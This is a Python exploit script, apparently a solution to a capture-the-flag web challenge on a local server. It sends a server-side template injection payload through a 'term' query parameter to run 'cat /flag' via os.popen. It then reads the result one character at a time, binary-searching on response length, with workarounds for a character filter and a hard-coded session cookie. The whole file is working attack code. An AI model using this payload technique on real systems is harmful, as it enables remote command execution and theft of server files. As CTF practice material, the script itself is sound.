#!/usr/bin/env python3
import urllib.request, urllib.parse, sys

COOKIE = 'session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
BASE = 'http://127.0.0.1:32806/amortization'

def get_size(payload):
    url = f"{BASE}?term={urllib.parse.quote(payload, safe='')}"
    req = urllib.request.Request(url)
    req.add_header('Cookie', COOKIE)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return len(resp.read())
    except urllib.error.HTTPError as e:
        return -e.code
    except:
        return -999

def is_true(pos, op, char):
    p = f"(cycler.__init__.__globals__['os'].popen('cat /flag').read()[{pos}]{op}'{char}')+1"
    s = get_size(p)
    if s >= 1139:
        return True
    elif 900 <= s <= 1100:
        return False
    return None

# Known: flag[0]='f', flag[1]='l', flag[2]='a', flag[3]='g'
flag = 'flag'
print(f'Starting from pos 4, flag so far: {flag}')
sys.stdout.flush()

for pos in range(4, 80):
    lo, hi = 32, 126
    error = False
    
    while lo <= hi:
        mid = (lo + hi) // 2
        # Avoid filter-blocked chars as threshold values
        if mid in (123, 125, 39, 10):  # { } ' \n
            mid += 1 if mid <= 124 else -1
            if mid > hi: break
            if mid < lo: break
        
        c = chr(mid)
        if c == "'":
            lo = mid + 1
            continue
        if c == '{':
            # Test: flag[pos] > '|' (124)
            r = is_true(pos, '>', '|')
            if r is None:
                error = True
                break
            if r:  # flag[pos] > '|', so > '{'
                lo = 125
            else:
                # flag[pos] <= '|', so could be { (123) or | (124) or less
                hi = 122
            continue
        if c == '}':
            lo = mid + 1
            continue
        
        r = is_true(pos, '>', c)
        if r is None:
            error = True
            break
        if r:
            lo = mid + 1
        else:
            hi = mid - 1
    
    if error:
        print(f'pos={pos}: ERROR (500 or filter), stopping')
        break
    
    char_val = lo
    if char_val > 126 or char_val < 32:
        print(f'pos={pos}: out of range ({char_val}), stopping')
        break
    
    # Determine if it's { or } by neighbor tests
    if char_val == 123:
        # Verify: > 'z' True AND > '|' False means char is { or | 
        t1 = is_true(pos, '>', 'z')
        t2 = is_true(pos, '>', '|')
        if t1 and not t2:
            # char is in (z, |] i.e. { or |
            # Try == '|' via > '{' logic: > '{' is blocked, use >= logic
            # If flag[pos] > 'z' and NOT flag[pos] > '|', char is { or |
            # { = 123, | = 124. Test > '{' blocked. Instead test flag[pos] == '|'
            t3 = is_true(pos, '==', '|')
            if t3:
                flag += '|'
            else:
                flag += '{'
        elif t1 and t2:
            flag += '}'
        else:
            flag += '{'  # default assumption
    elif char_val == 125:
        flag += '}'
    else:
        # Verify with ==
        c = chr(char_val)
        if c != "'":
            v = is_true(pos, '==', c)
            if v is True:
                flag += c
            elif v is False:
                # Off by one
                c2 = chr(char_val - 1)
                v2 = is_true(pos, '==', c2) if c2 != "'" else None
                if v2:
                    flag += c2
                else:
                    flag += c
            else:
                flag += c
        else:
            flag += "'"
    
    print(f'pos={pos:2d} char={flag[-1]} (ascii={ord(flag[-1])}) flag={flag}')
    sys.stdout.flush()

print(f'\n=== FLAG: {flag} ===')
